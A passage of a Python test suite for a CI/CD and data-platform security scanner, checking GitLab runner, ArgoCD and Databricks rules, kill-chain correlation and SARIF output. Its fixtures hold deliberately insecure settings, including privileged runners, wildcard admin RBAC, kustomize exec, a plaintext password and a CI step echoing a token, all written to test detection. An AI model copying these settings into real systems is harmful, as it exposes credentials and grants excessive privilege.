        self.assertIn("GLCI-001", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_glci_001_k8s_privileged(self):
        toml = "concurrent = 4\n[[runners]]\nname = 'k1'\nexecutor = 'kubernetes'\n[runners.kubernetes]\nprivileged = true\n"
        self.assertIn("GLCI-001", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_glci_002_docker_missing_cap_drop(self):
        toml = "concurrent = 4\n[[runners]]\nname = 'd1'\nexecutor = 'docker'\n[runners.docker]\nprivileged = false\nmemory = '1g'\ncpus = '1'\n"
        self.assertIn("GLCI-002", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_glci_002_k8s_hardened_passes(self):
        toml = """
concurrent = 8
[[runners]]
name = "k8s-hardened"
executor = "kubernetes"
run_untagged = false
[runners.kubernetes]
privileged = false
memory_limit = "2Gi"
cpu_limit = "1000m"
[runners.kubernetes.pod_security_context]
run_as_non_root = true
[runners.kubernetes.build_container_security_context]
allow_privilege_escalation = false
[runners.kubernetes.build_container_security_context.capabilities]
drop = ["ALL"]
"""
        self.assertEqual([], glci.audit_runner_toml(toml))

    def test_toml_glci_008_run_untagged(self):
        toml = "concurrent = 4\n[[runners]]\nname = 'r-open'\nexecutor = 'kubernetes'\nrun_untagged = true\n"
        self.assertIn("GLCI-008", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_glci_014_concurrent_excessive(self):
        toml = "concurrent = 200\n[[runners]]\nname = 'r1'\nexecutor = 'shell'\n"
        self.assertIn("GLCI-014", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_glci_014_missing_k8s_memory_limit(self):
        toml = "concurrent = 5\n[[runners]]\nname = 'k2'\nexecutor = 'kubernetes'\n[runners.kubernetes]\nprivileged = false\n"
        self.assertIn("GLCI-014", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_glci_014_missing_docker_cpus(self):
        toml = "concurrent = 5\n[[runners]]\nname = 'd2'\nexecutor = 'docker'\n[runners.docker]\nprivileged = false\ncap_drop = ['ALL']\nsecurity_opt = ['no-new-privileges:true']\n"
        self.assertIn("GLCI-014", _rule_ids(glci.audit_runner_toml(toml)))

    def test_toml_docker_hardened_passes(self):
        toml = """
concurrent = 6
[[runners]]
name = "docker-secure"
executor = "docker"
run_untagged = false
[runners.docker]
privileged = false
cap_drop = ["ALL"]
security_opt = ["no-new-privileges:true", "seccomp=default"]
memory = "2g"
cpus = "2"
"""
        self.assertEqual([], glci.audit_runner_toml(toml))

    def test_yaml_clean_hardened_pipeline_zero_findings(self):
        d = "b" * 64
        yml = f"""
include:
  - project: 'platform/sec-ci'
    ref: 0123456789abcdef0123456789abcdef01234567
    file: '/gates.yml'
deploy_prod:
  image: registry.corp/deployer:1.4@sha256:{d}
  environment: production
  tags:
    - prod-k8s-ephemeral
  id_tokens:
    CLOUD_OIDC:
      aud: https://sts.amazonaws.com
  rules:
    - if: '$CI_COMMIT_REF_PROTECTED == "true"'
  script:
    - syft dir:. -o cyclonedx-json > sbom.json
    - cosign verify registry.corp/app@sha256:{d}
  artifacts:
    expire_in: 7 days
    paths:
      - sbom.json
"""
        self.assertEqual([], glci.audit_gitlab_ci_yaml(yml))


# ============================================================================
# PILLAR III: ARGOCD GITOPS SECURITY (ARGO-001 .. ARGO-015) - 50 TESTS
# ============================================================================
class TestArgoCDGitOpsJSON(unittest.TestCase):
    """30 tests: Positive and Negative JSON snapshot coverage for ARGO-001..015."""

    def test_argo_001_default_project_detected(self):
        snap = {"applications": [{"name": "payments-api", "project": "default"}]}
        self.assertIn("ARGO-001", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_001_dedicated_project_passes(self):
        snap = {"applications": [{"name": "payments-api", "project": "payments-prod"}]}
        self.assertNotIn("ARGO-001", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_002_wildcard_source_repos_detected(self):
        snap = {"app_projects": [{"name": "lakehouse", "source_repos": ["*"], "signature_keys": ["K1"], "orphaned_resources": {"warn": True}, "sync_windows": [{"kind": "allow"}]}]}
        self.assertIn("ARGO-002", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_002_explicit_https_source_repo_passes(self):
        snap = {"app_projects": [{"name": "lakehouse", "source_repos": ["https://gitlab.corp/gitops/lakehouse.git"], "signature_keys": ["K1"], "orphaned_resources": {"warn": True}, "sync_windows": [{"kind": "allow"}]}]}
        self.assertNotIn("ARGO-002", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_003_wildcard_destination_ns_detected(self):
        snap = {"app_projects": [{"name": "lakehouse", "destinations": [{"server": "https://k8s.local", "namespace": "*"}]}]}
        self.assertIn("ARGO-003", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_003_explicit_destination_passes(self):
        snap = {"app_projects": [{"name": "lakehouse", "destinations": [{"server": "https://k8s.local", "namespace": "lakehouse-prod"}]}]}
        self.assertNotIn("ARGO-003", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_004_policy_default_admin_detected(self):
        snap = {"rbac": {"policy_default": "role:admin", "policy_csv": ""}}
        self.assertIn("ARGO-004", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_004_deny_by_default_rbac_passes(self):
        snap = {"rbac": {"policy_default": "", "policy_csv": "p, role:readonly, applications, get, lakehouse/*, allow"}}
        self.assertNotIn("ARGO-004", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_005_wildcard_cluster_resource_whitelist_detected(self):
        snap = {"app_projects": [{"name": "core", "cluster_resource_whitelist": [{"group": "*", "kind": "*"}]}]}
        self.assertIn("ARGO-005", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_005_empty_cluster_resource_whitelist_passes(self):
        snap = {"app_projects": [{"name": "core", "cluster_resource_whitelist": []}]}
        self.assertNotIn("ARGO-005", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_006_missing_gpg_signature_keys_detected(self):
        snap = {"app_projects": [{"name": "core", "signature_keys": []}]}
        self.assertIn("ARGO-006", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_006_with_gpg_signature_keys_passes(self):
        snap = {"app_projects": [{"name": "core", "signature_keys": [{"keyID": "4AEE18F83AFDEB23"}]}]}
        self.assertNotIn("ARGO-006", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_007_missing_webhook_secret_detected(self):
        snap = {"argocd_cm": {"webhook_secret_configured": False, "webhook_url": "http://argocd.local/api/webhook"}}
        self.assertIn("ARGO-007", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_007_https_hmac_webhook_passes(self):
        snap = {"argocd_cm": {"webhook_secret_configured": True, "webhook_url": "https://argocd.corp/api/webhook"}}
        self.assertNotIn("ARGO-007", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_008_admin_enabled_detected(self):
        snap = {"argocd_cm": {"admin_enabled": True}}
        self.assertIn("ARGO-008", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_008_admin_disabled_passes(self):
        snap = {"argocd_cm": {"admin_enabled": False}}
        self.assertNotIn("ARGO-008", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_009_unsafe_automated_prune_prod_detected(self):
        snap = {"applications": [{"name": "lakehouse-jobs", "project": "lakehouse", "environment": "prod", "sync_policy": {"automated": {"prune": True, "selfHeal": True}}}]}
        self.assertIn("ARGO-009", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_009_manual_or_windowed_sync_passes(self):
        snap = {"applications": [{"name": "lakehouse-jobs", "project": "lakehouse", "environment": "prod", "protected_by_sync_window": True, "sync_policy": {"automated": {"prune": False}}}]}
        self.assertNotIn("ARGO-009", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_010_kustomize_enable_exec_detected(self):
        snap = {"argocd_cm": {"kustomize_build_options": "--enable-exec --enable-alpha-plugins"}}
        self.assertIn("ARGO-010", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_010_safe_kustomize_options_passes(self):
        snap = {"argocd_cm": {"kustomize_build_options": "--load-restrictor LoadRestrictionsRootOnly"}}
        self.assertNotIn("ARGO-010", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_011_plaintext_git_secret_detected(self):
        snap = {"git_secrets": [{"name": "db-creds", "encryption": "plaintext"}]}
        self.assertIn("ARGO-011", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_011_eso_encrypted_secret_passes(self):
        snap = {"git_secrets": [{"name": "db-creds", "encryption": "external-secrets-operator"}]}
        self.assertNotIn("ARGO-011", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_012_repo_tls_insecure_detected(self):
        snap = {"repositories": [{"url": "https://git.corp/ops.git", "insecure": True}]}
        self.assertIn("ARGO-012", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_012_strict_tls13_passes(self):
        snap = {"argocd_cm": {"server_insecure": False, "repo_insecure": False, "tls_min_version": "1.3"}, "repositories": [{"url": "https://git.corp/ops.git", "insecure": False}]}
        self.assertNotIn("ARGO-012", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_013_sso_missing_groups_detected(self):
        snap = {"argocd_cm": {"sso_enabled": True, "sso_groups_mapped": False}}
        self.assertIn("ARGO-013", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_013_sso_groups_mapped_passes(self):
        snap = {"argocd_cm": {"sso_enabled": True, "sso_groups_mapped": True}}
        self.assertNotIn("ARGO-013", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_014_orphaned_resources_disabled_detected(self):
        snap = {"app_projects": [{"name": "core", "orphaned_resources": {"warn": False}}]}
        self.assertIn("ARGO-014", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_014_orphaned_resources_warn_passes(self):
        snap = {"app_projects": [{"name": "core", "orphaned_resources": {"warn": True}}]}
        self.assertNotIn("ARGO-014", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_015_missing_sync_windows_prod_detected(self):
        snap = {"app_projects": [{"name": "core-prod", "environment": "prod", "sync_windows": []}]}
        self.assertIn("ARGO-015", _rule_ids(argo.audit_argocd_json(snap)))

    def test_argo_015_with_sync_windows_passes(self):
        snap = {"app_projects": [{"name": "core-prod", "environment": "prod", "sync_windows": [{"kind": "deny", "schedule": "0 22 * * *"}]}]}
        self.assertNotIn("ARGO-015", _rule_ids(argo.audit_argocd_json(snap)))


class TestArgoCDNativeYAML(unittest.TestCase):
    """20 tests: Native ArgoCD multi-document Kubernetes YAML parsing."""

    def test_yaml_argo_001_application_default_project(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: app1\nspec:\n  project: default\n"
        self.assertIn("ARGO-001", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_002_wildcard_source_repos(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: p1\nspec:\n  sourceRepos:\n    - '*'\n"
        self.assertIn("ARGO-002", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_002_http_source_repo(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: p1\nspec:\n  sourceRepos:\n    - http://git.internal/app.git\n"
        self.assertIn("ARGO-002", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_003_wildcard_destination(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: p1\nspec:\n  destinations:\n    - server: https://kubernetes.default.svc\n      namespace: '*'\n"
        self.assertIn("ARGO-003", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_004_rbac_default_admin(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-rbac-cm\ndata:\n  policy.default: role:admin\n"
        self.assertIn("ARGO-004", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_004_rbac_wildcard_allow(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-rbac-cm\ndata:\n  policy.default: ''\n  policy.csv: |\n    p, role:dev, *, *, *, allow\n"
        self.assertIn("ARGO-004", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_005_cluster_resource_whitelist(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: p1\nspec:\n  clusterResourceWhitelist:\n    - group: '*'\n      kind: '*'\n"
        self.assertIn("ARGO-005", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_006_missing_signature_keys(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: p1\nspec:\n  sourceRepos:\n    - https://git.corp/a.git\n"
        self.assertIn("ARGO-006", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_007_empty_webhook_secret(self):
        yml = "apiVersion: v1\nkind: Secret\nmetadata:\n  name: argocd-secret\nstringData:\n  webhook.gitlab.secret: ''\n"
        self.assertIn("ARGO-007", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_008_admin_not_disabled(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-cm\ndata:\n  url: https://argocd.corp\n"
        self.assertIn("ARGO-008", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_009_prod_automated_prune(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: lakehouse-prod\nspec:\n  project: lakehouse\n  syncPolicy:\n    automated:\n      prune: true\n      selfHeal: true\n"
        self.assertIn("ARGO-009", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_010_kustomize_exec(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-cm\ndata:\n  admin.enabled: 'false'\n  kustomize.buildOptions: '--enable-exec'\n"
        self.assertIn("ARGO-010", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_011_plaintext_k8s_secret(self):
        yml = "apiVersion: v1\nkind: Secret\nmetadata:\n  name: prod-db-secret\nstringData:\n  password: supersecret123\n"
        self.assertIn("ARGO-011", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_011_sops_encrypted_secret_passes(self):
        yml = "apiVersion: v1\nkind: Secret\nmetadata:\n  name: prod-db-secret\nstringData:\n  password: ENC[AES256_GCM,data:xyz,type:str]\nsops:\n  kms:\n    - arn: arn:aws:kms:us-east-1:123:key/abc\n"
        self.assertNotIn("ARGO-011", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_012_cmd_params_server_insecure(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-cmd-params-cm\ndata:\n  server.insecure: 'true'\n"
        self.assertIn("ARGO-012", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_012_repo_secret_insecure(self):
        yml = "apiVersion: v1\nkind: Secret\nmetadata:\n  name: repo-ops\n  labels:\n    argocd.argoproj.io/secret-type: repository\nstringData:\n  url: https://git.corp/ops.git\n  insecure: 'true'\n"
        self.assertIn("ARGO-012", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_013_missing_oidc_groups(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-cm\ndata:\n  admin.enabled: 'false'\n  oidc.config: |\n    requestedScopes: ['openid', 'email']\n"
        self.assertIn("ARGO-013", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_014_orphaned_resources_false(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: dev-proj\nspec:\n  orphanedResources:\n    warn: false\n"
        self.assertIn("ARGO-014", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_argo_015_prod_missing_sync_windows(self):
        yml = "apiVersion: argoproj.io/v1alpha1\nkind: AppProject\nmetadata:\n  name: lakehouse-prod\nspec:\n  sourceRepos:\n    - https://git.corp/lake.git\n"
        self.assertIn("ARGO-015", _rule_ids(argo.audit_argocd_yaml(yml)))

    def test_yaml_hardened_multidoc_zero_findings(self):
        yml = """
apiVersion: argoproj.io/v1alpha1
kind: AppProject
metadata:
  name: lakehouse-prod
spec:
  sourceRepos:
    - https://gitlab.corp/gitops/lakehouse.git
  destinations:
    - server: https://kubernetes.default.svc
      namespace: lakehouse-prod
  signatureKeys:
    - keyID: 4AEE18F83AFDEB23
  orphanedResources:
    warn: true
  syncWindows:
    - kind: allow
      schedule: '0 9 * * 1-5'
      duration: 8h
---
apiVersion: v1
kind: ConfigMap
metadata:
  name: argocd-cm
data:
  url: https://argocd.corp
  admin.enabled: "false"
  oidc.config: |
    name: Okta
    requestedScopes: ["openid", "profile", "email", "groups"]
---
apiVersion: v1
kind: ConfigMap
metadata:
  name: argocd-rbac-cm
data:
  policy.default: ""
  policy.csv: |
    p, role:lakehouse-ops, applications, sync, lakehouse-prod/*, allow
"""
        self.assertEqual([], argo.audit_argocd_yaml(yml))


# ============================================================================
# CROSS-PLANE KILL-CHAINS (LGA-001..006), SARIF 2.1.0 & CLI TESTS - 41 TESTS
# ============================================================================
class TestCrossPlaneKillChainsAndSARIF(unittest.TestCase):
    """41 tests covering LGA-001..006, SARIF 2.1.0 schema, compliance, routing, and CLI."""

    def _f(self, rid: str, sev: str = "HIGH") -> dict:
        return {"rule_id": rid, "severity": sev, "pillar": "test", "title": rid, "resource": "r", "file_path": "f", "line": 1, "evidence": "e", "remediation": "rem", "cwe": "CWE-1", "compliance": ["SOC 2 CC6.1"]}

    def test_lga_001_triggered_glci001_and_argo001(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-001", "CRITICAL"), self._f("ARGO-001", "CRITICAL")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-001"])

    def test_lga_001_triggered_glci001_and_argo004(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-001", "CRITICAL"), self._f("ARGO-004", "CRITICAL")])
        self.assertIn("LGA-001", [k.chain_id for k in kcs])

    def test_lga_001_not_triggered_single_plane(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-001", "CRITICAL")])
        self.assertEqual(kcs, [])

    def test_lga_002_triggered_glci005_and_dbuc001(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-005", "CRITICAL"), self._f("DBUC-001", "CRITICAL")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-002"])

    def test_lga_002_triggered_glci005_and_dbuc002(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-005", "CRITICAL"), self._f("DBUC-002", "CRITICAL")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-002"])

    def test_lga_002_not_triggered_single_plane(self):
        kcs = gate.correlate_kill_chains([self._f("DBUC-001", "CRITICAL")])
        self.assertEqual(kcs, [])

    def test_lga_003_triggered_glci003_and_dbuc005(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-003", "CRITICAL"), self._f("DBUC-005", "CRITICAL")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-003"])

    def test_lga_003_triggered_glci003_and_dbuc009(self):
        kcs = gate.correlate_kill_chains([self._f("GLCI-003", "CRITICAL"), self._f("DBUC-009", "HIGH")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-003"])

    def test_lga_003_not_triggered_without_glci003(self):
        kcs = gate.correlate_kill_chains([self._f("DBUC-005", "CRITICAL")])
        self.assertEqual(kcs, [])

    def test_lga_004_triggered_argo006_and_dbuc008(self):
        kcs = gate.correlate_kill_chains([self._f("ARGO-006", "HIGH"), self._f("DBUC-008", "HIGH")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-004"])

    def test_lga_004_not_triggered_single_plane(self):
        kcs = gate.correlate_kill_chains([self._f("ARGO-006", "HIGH")])
        self.assertEqual(kcs, [])

    def test_lga_005_triggered_argo009_and_dbuc011(self):
        kcs = gate.correlate_kill_chains([self._f("ARGO-009", "HIGH"), self._f("DBUC-011", "HIGH")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-005"])

    def test_lga_005_not_triggered_single_plane(self):
        kcs = gate.correlate_kill_chains([self._f("DBUC-011", "HIGH")])
        self.assertEqual(kcs, [])

    def test_lga_006_triggered_dbuc003_and_argo004(self):
        kcs = gate.correlate_kill_chains([self._f("DBUC-003", "CRITICAL"), self._f("ARGO-004", "CRITICAL")])
        self.assertEqual([k.chain_id for k in kcs], ["LGA-006"])

    def test_lga_006_not_triggered_single_plane(self):
        kcs = gate.correlate_kill_chains([self._f("DBUC-003", "CRITICAL")])
        self.assertEqual(kcs, [])

    def test_all_six_kill_chains_simultaneous_correlation(self):
        findings = [
            self._f("GLCI-001"), self._f("ARGO-001"),
            self._f("GLCI-005"), self._f("DBUC-001"),
            self._f("GLCI-003"), self._f("DBUC-005"),
            self._f("ARGO-006"), self._f("DBUC-008"),
            self._f("ARGO-009"), self._f("DBUC-011"),
            self._f("DBUC-003"), self._f("ARGO-004"),
        ]
        chain_ids = [k.chain_id for k in gate.correlate_kill_chains(findings)]
        self.assertEqual(chain_ids, ["LGA-001", "LGA-002", "LGA-003", "LGA-004", "LGA-005", "LGA-006"])

    def test_rule_catalog_exact_45_plane_rules(self):
        self.assertEqual(len(dbuc.RULES), 15)
        self.assertEqual(len(glci.RULES), 15)
        self.assertEqual(len(argo.RULES), 15)

    def test_kill_chain_catalog_exact_6_chains(self):
        self.assertEqual(len(gate.KILL_CHAINS), 6)

    def test_sarif_driver_rules_count_is_51(self):
        sarif = gate.generate_sarif({
            "target": ".", "pillars": {}, "summary": {"total_findings": 0, "active_kill_chains": 0},
            "compliance_mapping": {}, "kill_chains": [], "findings": [],
        })
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 51)

    def test_sarif_schema_uri_is_oasis_2_1_0(self):
        sarif = gate.generate_sarif({
            "target": ".", "pillars": {}, "summary": {"total_findings": 0, "active_kill_chains": 0},
            "compliance_mapping": {}, "kill_chains": [], "findings": [],
        })
        self.assertIn("sarif-2.1.0", sarif["$schema"])

    def test_sarif_includes_product_alignment_metadata(self):
        sarif = gate.generate_sarif({
            "target": ".", "pillars": {}, "summary": {"total_findings": 0, "active_kill_chains": 0},
            "compliance_mapping": {}, "kill_chains": [], "findings": [],
        })
        align = sarif["runs"][0]["properties"]["product_alignment"]
        for tok in ("LS-116", "LS-117", "LS-115", "tool_245", "tool_246"):
            self.assertIn(tok, align)

    def test_sarif_results_include_both_findings_and_kill_chains(self):
        report = {
            "target": "/repo",
            "pillars": {"databricks_unity_catalog": 1, "gitlab_ci_runner": 1, "argocd_gitops": 0},
            "summary": {"total_findings": 2, "active_kill_chains": 1},
            "compliance_mapping": {},
            "findings": [self._f("GLCI-005", "CRITICAL"), self._f("DBUC-001", "CRITICAL")],
            "kill_chains": [k.to_dict() for k in gate.correlate_kill_chains([self._f("GLCI-005"), self._f("DBUC-001")])],
        }
        sarif = gate.generate_sarif(report)
        rids = [r["ruleId"] for r in sarif["runs"][0]["results"]]
        self.assertIn("GLCI-005", rids)
        self.assertIn("DBUC-001", rids)
        self.assertIn("LGA-002", rids)

    def test_evaluate_gate_pass_zero_findings(self):
        rep = {"summary": {"active_kill_chains": 0}, "findings": []}
        self.assertEqual(gate.evaluate_gate(rep, "HIGH"), 0)

    def test_evaluate_gate_pass_medium_under_high_threshold(self):
        rep = {"summary": {"active_kill_chains": 0}, "findings": [self._f("DBUC-007", "MEDIUM")]}
        self.assertEqual(gate.evaluate_gate(rep, "HIGH"), 0)

    def test_evaluate_gate_fail_medium_under_medium_threshold(self):
        rep = {"summary": {"active_kill_chains": 0}, "findings": [self._f("DBUC-007", "MEDIUM")]}
        self.assertEqual(gate.evaluate_gate(rep, "MEDIUM"), 2)

    def test_evaluate_gate_fail_on_active_kill_chain_even_critical_threshold(self):
        rep = {"summary": {"active_kill_chains": 1}, "findings": [self._f("ARGO-006", "HIGH"), self._f("DBUC-008", "HIGH")]}
        self.assertEqual(gate.evaluate_gate(rep, "CRITICAL"), 2)

    def test_end_to_end_repo_scan_multi_format_and_kill_chains(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "lakehouse.sql").write_text(
                "GRANT ALL PRIVILEGES ON METASTORE prod_ms TO `devs`;\n"
                "CREATE TABLE prod.crm.users (id INT, ssn STRING);\n",
                encoding="utf-8",
            )
            (root / ".gitlab-ci.yml").write_text(
                "include:\n  - project: 'sec/ci'\n    ref: main\n    file: '/a.yml'\n"
                "build:\n  services:\n    - docker:24-dind\n  script:\n    - echo $DATABRICKS_TOKEN\n",
                encoding="utf-8",
            )
            (root / "argocd.yaml").write_text(
                "apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: app1\nspec:\n  project: default\n",
                encoding="utf-8",
            )
            report = gate.scan_target(root)
            kc_ids = {k["chain_id"] for k in report["kill_chains"]}
            self.assertIn("LGA-001", kc_ids)
            self.assertIn("LGA-002", kc_ids)
            self.assertIn("LGA-003", kc_ids)
            self.assertGreaterEqual(report["pillars"]["databricks_unity_catalog"], 2)
            self.assertGreaterEqual(report["pillars"]["gitlab_ci_runner"], 3)
            self.assertGreaterEqual(report["pillars"]["argocd_gitops"], 1)

    def test_end_to_end_clean_repo_returns_exit_0(self):
        d = "c" * 64
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "lakehouse.tf").write_text(
                'resource "databricks_catalog" "prod_fin" {\n  name = "prod_finance"\n  isolation_mode = "ISOLATED"\n}\n',
                encoding="utf-8",
            )
            (root / "config.toml").write_text(
                'concurrent = 4\n[[runners]]\nname = "r1"\nexecutor = "docker"\nrun_untagged = false\n'
                '[runners.docker]\nprivileged = false\ncap_drop = ["ALL"]\nsecurity_opt = ["no-new-privileges:true"]\nmemory = "1g"\ncpus = "1"\n',
                encoding="utf-8",
            )
            (root / ".gitlab-ci.yml").write_text(
                f"build:\n  image: registry.corp/py:3.12@sha256:{d}\n  script:\n    - echo ok\n",
                encoding="utf-8",
            )
            sarif_out = root / "out.sarif"
            json_out = root / "out.json"
            rc = gate.main(["--target", str(root), "--sarif", str(sarif_out), "--json", str(json_out)])
            self.assertEqual(rc, 0)
            self.assertTrue(sarif_out.exists())
            self.assertTrue(json_out.exists())
            sarif_data = json.loads(sarif_out.read_text(encoding="utf-8"))
            self.assertEqual(len(sarif_data["runs"][0]["results"]), 0)

    def test_cli_unified_fail_closed_exit_2_on_violation(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "bad.sql").write_text("GRANT ALL PRIVILEGES ON METASTORE m TO `devs`;", encoding="utf-8")
            sarif_out = root / "out.sarif"
            rc = gate.main(["--target", str(root), "--sarif", str(sarif_out)])
            self.assertEqual(rc, 2)
            self.assertTrue(sarif_out.exists())

    def test_cli_unified_missing_target_fails_closed(self):
        rc = gate.main(["--target", "/nonexistent/path/for/book202"])
        self.assertEqual(rc, 2)

    def test_cli_dbuc_standalone_pass_and_fail(self):
        with tempfile.TemporaryDirectory() as tmp:
            good = Path(tmp) / "good.sql"
            good.write_text("GRANT SELECT ON TABLE prod.a.b TO `analysts`;", encoding="utf-8")
            self.assertEqual(dbuc.main(["--target", str(good), "--json", str(Path(tmp) / "g.json")]), 0)
            bad = Path(tmp) / "bad.sql"
            bad.write_text("GRANT ALL PRIVILEGES ON METASTORE prod_ms TO `analysts`;", encoding="utf-8")
            self.assertEqual(dbuc.main(["--target", str(bad), "--json", str(Path(tmp) / "b.json")]), 2)

    def test_cli_glci_standalone_pass_and_fail(self):
        with tempfile.TemporaryDirectory() as tmp:
            good = Path(tmp) / "good.toml"
            good.write_text('concurrent = 4\n[[runners]]\nname = "r"\nexecutor = "docker"\n[runners.docker]\nprivileged = false\ncap_drop = ["ALL"]\nsecurity_opt = ["no-new-privileges:true"]\nmemory = "1g"\ncpus = "1"\n', encoding="utf-8")
            self.assertEqual(glci.main(["--target", str(good), "--json", str(Path(tmp) / "g.json")]), 0)
            bad = Path(tmp) / "bad.toml"
            bad.write_text('concurrent = 4\n[[runners]]\nname = "r"\nexecutor = "docker"\n[runners.docker]\nprivileged = true\n', encoding="utf-8")
            self.assertEqual(glci.main(["--target", str(bad), "--json", str(Path(tmp) / "b.json")]), 2)

    def test_cli_argo_standalone_pass_and_fail(self):
        with tempfile.TemporaryDirectory() as tmp:
            good = Path(tmp) / "good.yaml"
            good.write_text("apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: app\nspec:\n  project: fin-prod\n", encoding="utf-8")
            self.assertEqual(argo.main(["--target", str(good), "--json", str(Path(tmp) / "g.json")]), 0)
            bad = Path(tmp) / "bad.yaml"
            bad.write_text("apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: app\nspec:\n  project: default\n", encoding="utf-8")
            self.assertEqual(argo.main(["--target", str(bad), "--json", str(Path(tmp) / "b.json")]), 2)

    def test_compliance_mapping_populates_all_5_frameworks(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "u.sql").write_text("GRANT ALL PRIVILEGES ON METASTORE m TO `devs`;", encoding="utf-8")
            (root / "c.yml").write_text("include:\n  - project: 'a/b'\n    ref: main\n    file: '/x.yml'\n", encoding="utf-8")
            (root / "a.yaml").write_text("apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: x\nspec:\n  project: default\n", encoding="utf-8")
            report = gate.scan_target(root)
            for fw in gate.COMPLIANCE_FRAMEWORKS:
                self.assertIn(fw, report["compliance_mapping"])
                self.assertGreater(len(report["compliance_mapping"][fw]), 0)

    def test_yaml_routing_does_not_misroute_argocd_to_gitlab(self):
        with tempfile.TemporaryDirectory() as tmp:
